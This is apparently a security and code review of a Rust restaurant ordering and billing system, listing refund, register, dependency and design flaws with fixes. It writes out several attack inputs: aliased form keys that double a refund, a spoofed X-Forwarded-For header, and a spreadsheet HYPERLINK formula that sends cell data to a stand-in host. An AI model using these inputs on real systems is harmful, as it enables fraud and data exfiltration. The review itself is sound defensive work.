# Whole-app review: TIMuRu restaurant order system

Reviewed 2026-12-13 on branch `spec-alignment-phase-2` (working
tree as found, including the uncommitted UX Wave 4 changes).
Scope: the `server`, `app` and `configuration` crates (~73k lines
of Rust), the migrations, and spot checks of the templates and JS.

**Method.** This was mostly a static review: I read the code
paths, and each finding cites the file and line. I also ran
these tools:

| Check | Result |
|---|---|
| `cargo clippy --all-targets` (default lints) | clean |
| `cargo fmt --check` | clean |
| `cargo test --workspace` | 154 unit tests, all pass |
| `cargo audit` | **fails: 5 vulnerabilities** (see H4) |
| `cargo clippy -W clippy::pedantic` | mostly doc and `must_use` noise; ~150 "large future" warnings (see L9) |

The `scripts/test_*.sh` suites and the browser rig were **not**
run in this review. Anything marked *Confirmed* was proven by
reading the code, not by running an exploit. Every High fix
should land with a suite case that reproduces the problem first.

**Severity.** *High*: money, permissions or security can be
wrong today. *Medium*: correctness or robustness risk, or a
design problem that is already causing bugs. *Low*: hygiene and
maintainability.

**Money-rule note (CLAUDE.md).** H1, H2 and H3 touch money
paths. Each fix below enforces a rule the spec already states,
and none invents a new one. Even so, they need the owner's
approval before they are built.

---

## Summary

| # | Severity | Area | Finding |
|---|---|---|---|
| H1 | High | Refunds | A crafted item return can refund more than a line is worth |
| H2 | High | Refunds / RBAC | `payment_id` is not tied to the bill or order in the URL, so a refund can cross branches |
| H3 | High | Register | Table-bill payments are still accepted after the Z-close; the close is not atomic |
| H4 | High | Dependencies | `cargo audit` is red, so `scripts/check.sh` fails today |
| H5 | High* | Security | `X-Forwarded-For` trusts the client-supplied first hop (*only on the AWS/ALB deployment) |
| M1 | Medium | DB | Pool connections are used inside open transactions |
| M2 | Medium | Takeout | Reorder is authorised by phone number alone |
| M3 | Medium | Audit | Money actions are audited after commit, best-effort |
| M4 | Medium | DB roles | Money ledgers are deletable by the runtime role |
| M5 | Medium | Exports | CSV formula injection in the audit and menu exports |
| M6 | Medium | Design | Statuses and payment methods are bare strings (~130 literals) |
| M7 | Medium | Design / i18n | Services return localised strings and sentinel strings; Japanese is hard-coded outside the catalogues |
| M8 | Medium | Reports | Three copies of the business-date rule; the date predicate can't use an index |
| M9 | Medium | Cart | Option price deltas are snapshotted while the item price is live |
| M10 | Medium | Printing | Every CloudPRNT poll reloads all settings and may run Argon2 |
| M11 | Medium | HTTP | No panic catcher, no request timeout |
| L1–L14 | Low | Various | Hygiene, performance and structure (see the end of this document) |

---

## High

### H1 — Item return can refund more than the line is worth *(Confirmed)*

**Where:** `app/src/controllers/staff/billing.rs:1741-1754`,
`app/src/controllers/staff/orders.rs:1805-1818`,
`app/src/services/refund_service.rs` (`create_item_return`, the
line loop around L190-240).

**What happens:** the controllers turn the form into a
`HashMap<String, String>`, then parse each `qty_<id>` key with
`parse::<i64>()`. The keys `qty_7`, `qty_07` and `qty_+7` are
different map keys, but all three parse to order item 7. So
duplicates reach the service.

For each line, the service reads `refunded_quantity_in_tx` and
`refunded_amount_in_tx` from the database. Those reads don't
include the earlier lines of the same request, because those
lines haven't been inserted yet. Each duplicate therefore passes
the "remaining quantity" guard on its own, and `return_amount`
gives back the line's full remaining amount each time.

The only cap left is the payment's remainder. On a session
payment that covers several lines, that cap is larger than any
one line.

**Example:** one payment of ¥2,000 covers line A (¥1,000, qty 1)
and line B (¥1,000, qty 1). Posting `qty_A=1&qty_0A=1` refunds
¥2,000 "for line A". That breaks the spec rule (§2.4) that
cumulative refunds per line never exceed the line's net total.

**Related race:** on a split bill, two payments can cover the
same session. Two concurrent returns of the same line through
different payments lock *different* payment rows. Both read the
same `refunded_qty` and both pass.

**Recommended fix:**
1. In `create_item_return`, merge the input by `order_item_id`
   before any check, either summing the quantities or rejecting
   duplicates. Do this in the service so that every caller is
   covered.
2. Lock the order item rows before reading their refunded
   totals: `SELECT ... FROM order_items WHERE id = ANY($1) ORDER
   BY id FOR UPDATE`. Ordering by id keeps the lock order fixed
   and avoids deadlocks.
3. Optional backstop: before commit, re-check
   `SUM(refund_items.amount_yen) <= order_items.line_total_yen`
   for the touched lines inside the transaction, and fail the
   transaction if it is violated.
4. Tamper suite: add aliased keys (`qty_07`, `qty_+7`) and a
   duplicate key, and expect a refusal with no `refunds` row.

### H2 — Refund `payment_id` is not bound to the bill or order in the URL *(Confirmed)*

**Where:** `staff/billing.rs` `refund` (L1715-1778) and
`staff/orders.rs` `refund_order` (L1780-1830).

**What happens:** `guard_session` / `guard_order` prove that the
**URL id** belongs to the working branch. But `payment_id` comes
from the form body and is passed straight to
`refund_service::create_item_return`. The service loads that
payment and checks that the returned lines belong to *the
payment's* owner. It never compares that owner to the URL's id,
or the payment's branch to the staff member's working branch.

Consequences:
- A `register_admin` user in branch A can refund a branch-B
  payment by posting `/admin/billing/{any-A-session}/refund`
  with a branch-B `payment_id` and line ids. That breaks the W1
  rule that another branch's rows "read as absent".
- The audit row is written against the URL's session (`Some(id)`),
  not the session that was actually refunded. The audit trail is
  then wrong.

The other handlers that take a second id (`resolve_call`,
`reprint`, `dismiss_print_job`) branch-check that id correctly.
Refund is the outlier.

**Recommended fix:** pass the expected owner and branch into the
service and refuse on any mismatch, as `NotFound` so that
existence isn't leaked:

```rust
pub async fn create_item_return(
    pool: &PgPool, staff_id: i64, branch_id: i64,
    expected: RefundOwner, payment_id: i64, reason: &str, lines: &[ReturnLine],
) -> Result<i64, AppError> {
    // after find_in_tx:
    if payment.branch_id != branch_id || owner_of(&payment) != Some(expected) {
        return Err(AppError::NotFound);
    }
```

Add a branches-suite case where a branch-A admin refunds a
branch-B payment and expect a 404 with no row written.

### H3 — Table-bill payments are still accepted after the Z-close; the close is not atomic *(Confirmed)*

**Where:** `app/src/services/billing_service.rs`
`record_counter_payment` (L801-950); `app/src/services/register_service.rs`
`record_close` (L691-750) and `record_closing` (~L550-590).

**What happens:**
- Takeout Pay-now refuses a closed business day
  (`ordering_service.rs:691`, rule WQ-3), and so do refunds
  (`refund_service.rs:148, 334`). The **dine-in counter payment
  doesn't**. `record_close` explicitly allows closing with open
  bills (`open_bills_confirmed`). A bill still standing after the
  close can then be paid, and the payment's business date is the
  closed date. The certified Z figures no longer match that day's
  payments.
- `record_close` works like this: it reads `exists_close`, reads
  the open bills, computes `daily_summary`, inserts the closing,
  then inserts the carry-forward float. Every one of those steps
  runs on `pool`, outside any transaction:
  - A payment that commits between the summary and the insert is
    missing from the certified totals.
  - If the carry-forward insert fails, the day is closed with no
    next-day float, and the close can't be retried.
  - Two closes at the same moment are only stopped by the unique
    index. The loser gets a 500 instead of the "already closed"
    message.

**Recommended fix:**
1. Make a per-branch "register lock" the serialisation point. In
   `record_close`, open one transaction and run
   `SELECT 1 FROM branches WHERE id=$1 FOR UPDATE`. Then, in that
   same transaction, re-check `exists_close`, compute the summary
   (on `&mut *tx`, see M1), insert the closing and insert the
   carry-forward float, and commit.
2. Every money write that is dated to the business day (counter
   payment, Pay-now, refund, void, cash in/out) takes
   `SELECT 1 FROM branches WHERE id=$1 FOR SHARE` in its own
   transaction, then calls one shared helper,
   `ensure_day_open_in_tx(&mut tx, branch_id)`. Today that guard
   is copied into three places and missing from a fourth.
3. Map a unique-index violation on `uq_register_closings_close`
   to the "already closed" conflict message.
4. Register suite: close the day with a bill still open, then try
   to pay it. Expect a refusal (or whatever the owner decides;
   see the money-rule note above).

### H4 — `cargo audit` is red, so the local gate fails *(Confirmed)*

`scripts/check.sh` ends with `cargo audit`. It currently reports
5 vulnerabilities:

| Crate | Version | Advisory | Fix |
|---|---|---|---|
| serde_json | 1.0.154 | RUSTSEC-2026-0650 (stack overflow parsing `Value` from untrusted input), -0649, -0659 | ≥ 1.0.157 |
| cookie | 0.18.2 | RUSTSEC-2026-0594 (private-cookie nonce reuse after fork) | ≥ 0.18.3 |
| url | 2.5.8 | RUSTSEC-2026-0592 (stack overflow in `Url::origin`) | ≥ 2.5.9 |

The serde_json advisory is the one that matters most. The
CloudPRNT poll body (`/cloudprnt` POST, up to 64 KiB, before
authentication) is untrusted JSON.

Warnings: `chrono` and `basic-toml` are unmaintained, and
`serde`/`serde_core`/`serde_derive` 1.0.229 and
`pin-project-lite` 0.2.17 are **yanked**.

**Recommended fix:** `cargo update -p serde_json -p cookie -p url
-p serde -p pin-project-lite`, then run `scripts/check.sh` and
the suites. Record a decision on `chrono` (keep it with a note in
`.cargo/audit.toml`, or plan a move to `jiff`/`time`).

### H5 — `X-Forwarded-For`: the first hop is client-controlled *(Confirmed in code; deployment-conditional)*

**Where:** `app/src/session.rs` `client_ip`, used by
`staff_ip_guard::effective_ip`.

**What happens:** with `TRUST_PROXY_HEADERS=1` (the documented
AWS/ALB mode), the code takes the **first** `X-Forwarded-For`
entry. An AWS ALB *appends* the real peer to whatever header the
client sent, so the first entry is whatever the client wrote.
Behind an ALB, `X-Forwarded-For: 127.0.0.1` would bypass the
**staff IP allowlist** and give every attempt a fresh
**login / lookup throttle** bucket.

The Cloudflare-tunnel path (`CF-Connecting-IP` from a trusted
peer) is not affected.

**Recommended fix:** take the right-most entry, or, more
generally, skip `N` trusted hops from the right
(`trusted_proxy_hops` in config, default 1). Read the env flag
once into `CONFIG` instead of calling `std::env::var` on every
request. The same flag is read separately at
`staff/printers.rs:234`. Add unit tests with a spoofed left-most
entry.

---

## Medium

### M1 — Pool connections used inside open transactions

**Where:**
- `billing_service.rs:419` — `list_for_session(pool…)`
- `billing_service.rs:434` — `live_rate_groups(pool…)`
- `billing_service.rs:688` — `compute_bill(pool…)` inside `request_bill`'s transaction
- `refund_service.rs:145` — `current_business_date(pool…)`
- `ordering_service.rs:691` — `current_business_date(pool…)`

**Why it matters:**
1. **Consistency.** These reads run on another connection under
   READ COMMITTED. The session row lock only fences writers that
   take the same lock. A staff cancel or line edit that doesn't
   take the lock can land between the read and the freeze. Then
   the frozen total doesn't match the lines frozen with it.
2. **Pool starvation.** A request holds one connection for its
   transaction and asks for a second one. Under a burst of 15 or
   more such requests (the pool's `max_connections`), every
   request holds one connection and waits for another. All of
   them stall until the 2-second acquire timeout fails them.

**Recommended fix:** make the read helpers take
`&mut PgConnection` (or `impl PgExecutor<'_>`), and call them
with `&mut *tx` inside transactions. `compute_bill` should become
`compute_bill_on(conn, id)`, with a thin `pool` wrapper for the
read-only pages. A grep rule in `scripts/lint_templates.py`
(or a clippy `disallowed_methods` entry) can flag `(pool` between
`begin()` and `commit()`.

### M2 — Takeout reorder is authorised by phone alone

**Where:** `controllers/customer/takeout.rs` `reorder`.

**What happens:** the handler allows the reorder when the session
owns the order **or** when the posted phone number matches
`order.customer_phone`. Order ids are sequential, and this path
has no throttle. Anyone who knows a customer's phone number can
walk order ids and load that customer's order contents into
their own cart.

The status lookup deliberately requires *pickup number + phone*
and is throttled for exactly this reason. Reorder skips both.

**Recommended fix:** require session ownership, or the same
pickup + phone pair as the status lookup (pass the pickup number
as a hidden field from the status page). Run the attempt through
`auth_throttle::lookup_*`. Also delete the dead `let _ = en;`.

### M3 — Money actions are audited after commit, best-effort

**Where:** `controllers/staff/mod.rs:95` `audit()`, which writes
on `pool` after the service has committed and only logs a
failure.

**Why it matters:** a refund, void, comp, discount, payment or
Z-close can succeed with no audit row. Spec D12 treats the audit
log as the forensic record, and `staff_audit_logs` is the one
table the runtime role may only append to. For money actions,
"succeeded but unaudited" shouldn't be a possible state.

**Recommended fix:** add
`audit_repository::record_in_tx(&mut tx, …)` and call it inside
the service transaction for every money action, so the action and
its audit row commit together or not at all. Keep the
post-commit, best-effort `audit()` for non-money events such as
login and language.

### M4 — Money ledgers are deletable by the runtime role

**Where:** `app/src/db.rs` `APPEND_ONLY_TABLES = ["staff_audit_logs"]`.

**What happens:** the code never issues UPDATE or DELETE against
`refunds`, `refund_items`, `register_closings`, `stock_movements`
or `cash_movements` (verified with grep). Yet the runtime role
still holds full DML on all of them, so the DB role split
(audit H1) protects only the audit log.

**Recommended fix:** add those five tables to
`APPEND_ONLY_TABLES`. First check that
`scripts/cleanup_fixtures.sh` deletes through the privileged role
and not the app role. Also, `ensure_runtime_role` runs
`REVOKE ALL` and then `GRANT` as separate autocommit statements.
Wrap them in one transaction so that a second running instance
never sees the role without its grants.

### M5 — CSV formula injection in exports

**Where:** `staff/audit.rs` (audit CSV export) and
`staff/menu_bulk.rs` (category and item export).

**What happens:** the audit log stores the **email typed on the
login form** (`staff.login_failed`), which anyone who can reach
`/admin` controls. A value like `=HYPERLINK("http://x/?"&A1)`
lands in the CSV and runs when an owner opens the export in
Excel. Menu names and descriptions are staff input, which is a
lower risk but the same bug.

**Recommended fix:** add one `csv_safe_cell(&str) -> Cow<str>`
helper. It prefixes `'` when a cell starts with `=`, `+`, `-`,
`@`, tab or CR, and is applied to every text cell in both
exports. Make sure the import side strips the prefix again, so a
round trip stays stable.

### M6 — Statuses and payment methods are bare strings

`"cancelled"`, `"voided"`, `"bill_requested"`, `"captured"`,
`"served"`, `"card_external"`, `"komoju"` and others appear in
about 130 places in Rust, and they are compared by hand. A typo
compiles and silently changes money logic: `compute_bill` and
`live_rate_groups` each repeat the "live order" filter, for
example. The awkward return type of `comp_order`
(`Result<Result<String, CompRefusal>, AppError>`, returning the
old status as a `String`) has the same root cause.

**Recommended fix:** move to enums one table at a time, starting
with the money states:

```rust
#[derive(sqlx::Type, Debug, Clone, Copy, PartialEq, Eq)]
#[sqlx(type_name = "text", rename_all = "snake_case")]
pub enum PaymentStatus { Pending, Captured, Failed, Cancelled }
```

Then `PaymentMethod`, `SessionStatus` and `OrderStatus`, each
with an `is_live()` helper, so the "not cancelled and not voided"
rule exists in exactly one place. The DB `CHECK` constraints stay
as the backstop. Templates can keep strings through `as_str()`.

### M7 — Services return localised strings and sentinel strings; Japanese is hard-coded outside the catalogues

**Where:**
- **Services return display text.** 181 calls to
  `staff_text::current()` sit inside `services/`, and the
  services return `AppError::Conflict(String)`.
- **Strings stand in for error kinds.** Callers match on
  `UNLOCK_HAS_PAYMENT = "unlock:has-payment"` and on
  `PAY_NOW_SHORT_PREFIX` + `"{tendered}:{total}"`.
- **Japanese is hard-coded in services.** `billing_service::request_bill`
  (L672, 685, 691, 723) returns JA-only text. An English-speaking
  staff member who presses Request bill on the billing page sees
  Japanese.
- **Inline EN/JA literals bypass the catalogues.**
  `controllers/customer/billing.rs:170-310` picks between `if en`
  literals instead of using the catalogues, which breaks the
  CLAUDE.md "no hard-coded strings" rule. The same goes for
  `register_service.rs` report labels (25 strings),
  `all_day.rs` (9), `refund_service.rs` (4) and
  `counter_entry.rs` (4). Printed tickets may be JA by design;
  if so, record that decision and move the strings into a
  catalogue anyway.
- `register_service::record_close` writes an English-only note
  ("Carried forward from the … closing") into a stored row.

**Why it matters:** domain code depends on a request-scoped task
local. Tests can't match on *why* something was refused. And the
customer surface gets staff-catalogue wording through shared
services.

**Recommended fix:** give each service a typed refusal enum
(`thiserror`), for example
`enum BillRefusal { AlreadyRequested, NothingToBill, HasPayment, DayClosed, … }`.
Wrap it as `AppError::Refused(Box<dyn Refusal>)`, or keep
per-service `Result<Result<T, Refusal>, AppError>`, as
`PayRefusal` already does. Controllers map the refusal to the
correct catalogue (staff or customer) and locale. Migrate one
service at a time, starting with billing.

### M8 — Three copies of the business-date rule, and a predicate that can't use an index

**Where:**
- `models/jst.rs:73` `business_date_sql` (date minus 1 when the
  time is before the cutoff)
- `repositories/report_repository.rs:30` `business_date_expr`
  (timestamp minus a cutoff interval)
- the Rust function `business_date_of`

The two SQL forms are mathematically equivalent today. But a
money boundary written three ways will drift. Both SQL forms also
inline a subquery against `shop_profile` and wrap `created_at` in
a function. That means `WHERE {order_date} = $1` can't use
`idx_orders_branch (branch_id, created_at)` beyond the
`branch_id` prefix, so reports scan the branch's entire order
history.

**Recommended fix:** keep one Rust function,
`business_day_bounds(branch_id, date) -> (DateTime<Utc>, DateTime<Utc>)`,
which reads the cutoff once. Query with
`created_at >= $1 AND created_at < $2`. For per-day grouping in
range reports, bucket in Rust or group by the existing
expression over the already-narrowed range. Prove that nothing
changed by running `test_reconcile.sh`, `test_dashboard.sh` and
`test_register.sh` before and after.

### M9 — Option price deltas are snapshotted while the item price is live

**Where:** `cart_repository::list_lines_on` reads
`COALESCE(mi.price_yen, …)` live from `menu_items`, but takes
`price_delta_yen` from `cart_line_options`, which is copied at
add time.

**What happens:** if staff change an option's price while it sits
in a cart, the order uses the old delta and the new item price.
That's an inconsistent rule, even if it rarely matters.

**Recommended fix (owner decision):** pick one rule. Either both
are live, by joining `option_values` the way the item price is
joined, or both are snapshotted, with a "price changed" notice at
the review sheet. Live is the smaller change and matches what the
item price already does.

### M10 — Every CloudPRNT poll reloads all settings and may run Argon2

**Where:** `controllers/cloudprnt.rs` `gate`.

**What happens:** each printer poll (every few seconds, per
printer) calls `load_all_effective`, which reads every branch's
settings. When the credentials are stored from the settings page,
the poll also runs a full Argon2 verification on the blocking
pool that staff logins share. An unknown MAC runs Argon2 once per
branch. This is steady background CPU and DB load for no benefit.

**Recommended fix:** cache successful verifications. Key the
cache on `sha256(Authorization header)` together with a
settings-version stamp, and keep entries for about 5 minutes.
Cache the effective settings too, and invalidate them on save
(bump a version column, or use `LISTEN/NOTIFY`).

### M11 — No panic catcher, no request timeout

`tower-http` is built with the `catch-panic` feature, but
`CatchPanicLayer` is never layered. A handler panic drops the
connection instead of returning the styled 500 page. There is
also no `TimeoutLayer`, so a slow DB chain or a slow client holds
a connection with no upper bound.

**Recommended fix:** in `page_stack`, add `CatchPanicLayer` with
a custom handler that renders the surface's error page, and a
`TimeoutLayer` (e.g. 30 s, longer for the import and upload
routes).

---

## Low

**L1 — Unused dependencies and stale comments.**
`reqwest`, `aes-gcm`, `async-trait`, `sha1` and `rmp-serde` have
no `use` anywhere in `app/src`. The `Cargo.toml` comments refer
to `app/src/pii.rs` and TOTP, and neither exists. `db.rs:~92`
ends with a dangling comment ("Personal data at rest: any
pre-encryption rows are encrypted in place before…"). Removing
them shrinks the build and the audit surface. Dropping `reqwest`
is noted as an open owner decision, so confirm before removing
it.

**L2 — Misplaced doc comments in `routes.rs`.** The doc for
`create_router` sits on `top_not_found`, and the doc for
`error_backstop` sits on `from_kitchen_screen`. `cargo doc` shows
the wrong text. Move each block onto its function.

**L3 — The customer context hides DB errors.**
`controllers/customer/mod.rs` `bound_context` uses
`.ok().flatten()`. During a DB outage, guests see "please rescan
the QR" instead of an error, and nothing is logged. Log the error
and return the server-error page.

**L4 — Image decode limits.** `image_upload` decodes with the
crate's default limits (up to 512 MiB of allocation). A 20 MiB
upload that decompresses to a huge image can exhaust memory.
Admin-only, but cheap to fix: `ImageReader::limits(Limits {
max_image_width: Some(8000), max_image_height: Some(8000),
max_alloc: Some(256 << 20), .. })`.

**L5 — Uploads live in the source tree.**
`views/assets/images/uploads` mixes user data with versioned
assets. Move it to a configurable data directory, and serve it
through its own `ServeDir`.

**L6 — The print worker is serial and polls.** One unreachable
TCP printer costs up to 5 s per attempt, for every branch's queue
(one job per pass). Every 2 s the loop also runs
`list_branches` + `load_effective` per branch + two sweeps. Give
each station its own task (or use `join_all` per branch), and
wake on `LISTEN print_jobs` with a slow fallback poll.

**L7 — Committed `config.toml` is fully open.**
`staff_allowed_ips = ["0.0.0.0/0", "::/0"]` and
`cookie_secure = false`. That's fine for dev, but nothing warns
when the same file is used behind HTTPS. At startup, log a WARN
(or refuse to start) when `public_base_url` is `https://` and
`cookie_secure` is false, or when the allowlist is `0.0.0.0/0`.

**L8 — Per-handler boilerplate and repeated queries.** Almost
every staff handler repeats `gate(...)`, `branch_context(...)`,
`guard_*(...)` and `staff_text(...)`. `branch_context` calls
`branch_reach` twice: once directly, once through
`working_branch`. Introduce one extractor, for example
`StaffCtx<P: Permission>` carrying `{ staff, branch_id, reach,
text }`, that does the permission check and branch resolution
once. It removes a whole class of "forgot the gate" bugs, which
are currently caught only by the rbac suite.

**L9 — Large futures and modules.** Clippy pedantic reports ~150
handler futures between 28 KB and 57 KB. That's harmless at this
traffic, but it's a symptom of 200-line handlers. Several modules
are also very large: `counter_entry.rs` (3.2k lines),
`orders.rs` (2k), `items.rs` (1.8k), `staff_text.rs` (8.7k) and
`admin.js` (146 KB, 3.8k lines). Split them by sub-feature as
they're next touched: for example `counter_entry/{cart,drafts,
discounts,place}.rs`, and per-page JS modules.

**L10 — The login throttle is check-then-act.**
`staff_is_blocked` and `record_failure` are separate lock
acquisitions with an Argon2 verify in between. N concurrent
attempts all pass the check. Argon2's cost limits the damage.
For strictness, reserve the attempt under the lock before
verifying, and release it on success.

**L11 — DB error text reaches the screen.** `refund_gate`
returns `format!("permission check failed: {e}")` as a user
message (`staff/billing.rs:1452`). Log it and show the generic
catalogue error instead.

**L12 — Owner password could be logged at debug level.**
`ensure_runtime_role` formats the app-role password into
`ALTER ROLE … PASSWORD '…'`. With `RUST_LOG=sqlx=debug`, sqlx
logs the statement. Build the owner pool's connect options with
`.log_statements(LevelFilter::Off)`.

**L13 — The anonymous customer session is written on every GET.**
The CSRF middleware inserts a token into the customer session on
every request, so every visitor or bot hitting `/` creates a
`tower_sessions.session` row that lives for 12 h. Consider
creating the token only when the response actually contains a
form. Alternatively, use a signed double-submit cookie for
anonymous visitors.

**L14 — CSRF works by rewriting response bodies.** Every HTML
response is buffered (up to 8 MiB) and scanned for `<form`. Over
the per-route cap, forms go out *without* tokens: that page's
posts then fail with 403, with only a WARN in the log. Over
8 MiB, the body is dropped and an empty 200 is sent. It works
today, but it is costly and fails silently. The middleware
already accepts `X-CSRF-Token`. Long-term: render the token into
the base layout (`<meta name="csrf-token">` plus
`hx-headers`/hidden inputs from the template context) and retire
the rewriter.

**Small cleanups:**
- `set_session_bill_discount` takes an unused `_staff_id`.
- The `refund_service` module header still says "until the
  register worker's cutoff helper lands" (it has landed).
- `live_rate_groups` contains `let _ = order_id;`.

---

## What was checked and found sound

- **Order pricing comes from the DB.** Item prices are read live
  from `menu_items` at placement. Line quantity is capped at 20,
  custom prices at 1–999,999, and the unit price is floored at
  ¥0 (M13).
- **Dine-in placement.** It locks the session row, re-proves
  orderability on the transaction's connection, decrements stock
  in id order (no deadlocks), and queues tickets in the same
  transaction. The cart-signature check (UQ-3) holds.
- **Counter payment.** It re-derives the amount under
  `FOR UPDATE` on the session, refuses over-collection, and
  closes the session and queues the receipt in the same
  transaction. (H3 is only about the closed-day guard.)
- **Bill discount distribution.** It uses integer
  largest-remainder apportionment with a deterministic
  tie-break. Percent discounts floor per group.
- **Auth.** Argon2 runs on `spawn_blocking`, with timing
  equalisation for unknown emails. The session id is cycled at
  login, and the whole record is deleted at logout. CSRF tokens
  are compared in constant time and rotated on a principal or
  credential change.
- **Staff IP guard.** `CF-Connecting-IP` is honoured only from
  loopback or configured proxies (audit S1 holds).
- **Table tokens.** They are hash-only (SHA-256 of a random
  token). The table binding is re-checked against the current
  token hash on every customer request.
- **Branch scoping** on staff calls, reprints and print-job
  dismissals.
- **SQL.** Every `format!`-built query interpolates only
  server-side constants or `i64` branch ids. No request value
  reaches SQL text.
- **Templates.** `|safe` is used only for server-generated QR
  SVG and an Askama-rendered fragment. No user text reaches
  `innerHTML` in the JS.
- **Printing.** Print jobs are claimed with a token and settled
  conditionally. A DB unique index backs "one claim per station".
  TCP sends have connect and write timeouts.
- **Shutdown.** Background tasks are supervised, restarted on
  panic, and drained with a 10 s bound.

---

## Suggested order of work

1. **H4** (dependency bump). It's mechanical and turns the gate
   green.
2. **H1 + H2** together: both are in `create_item_return` and its
   two callers. Write the tamper and branches cases first.
3. **H3 + M1**, which share the transaction plumbing (`_on(conn)`
   readers, the per-branch register lock). This needs the owner's
   decision on paying open bills after the close.
4. **H5, M2, M5.** Small, contained security fixes.
5. **M3, M4.** Audit and ledger hardening.
6. **M6, M7, L8.** Structural refactors, done incrementally, one
   service or controller per change, with the suites as the
   safety net.
7. **M8–M11** and the remaining Low items as the code is next
   touched.

Each step follows the repo rules: workbook entry first, suites
standalone, then `cleanup_fixtures.sh` with the showcase data
verified, a browser check for any UI-visible change, and a commit
only after the owner approves.
